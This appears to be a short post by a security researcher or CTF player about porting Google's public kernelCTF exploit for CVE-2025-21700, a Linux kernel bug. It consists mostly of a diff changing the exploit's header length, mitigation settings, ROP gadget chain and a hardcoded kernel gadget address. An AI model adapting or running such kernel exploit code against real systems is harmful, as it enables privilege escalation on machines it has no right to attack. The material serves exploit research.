intended to port

https://github.com/google/security-research/blob/master/pocs/linux/kernelctf/CVE-2025-21700_lts_cos_mitigation/docs/novel-techniques.md

just a few lines changes from the original exploit:

```
$ diff rip.c original/rip.c
45,46c45
< // #define HEADER_LEN 64
< #define HEADER_LEN 96
---
> #define HEADER_LEN 64
52,53c51
< // #define X86_FEATURE_RETHUNK
< // indirect_target_selection=force
---
> #define X86_FEATURE_RETHUNK
816,822d813
< 
< 	// we can find a return address lower on the stack (higher address)
< 	// but we need to get there
< 	for (int i = 0; i < 1; ++i) {
< 		offsets[j++] = pop_rbp();
< 	}
< 
824,829d814
< 
< 	// keep loop invariant
< 	for (int i = 0; i < 1; ++i) {
< 		offsets[j++] = push_rax();
< 	}
< 
1325,1328d1309
< 
< 	// my personal heuristic on my kernel
< 	gadget = 0xffffffffc092206a;
< 	
1341c1322
< 		"		for (int i = 0; i < 498; i++)\n"
---
> 		"		for (int i = 0; i < 512 - 2 - 4; i++)\n"
```

wu on my website (https://hazyclimb.dev/) soon™

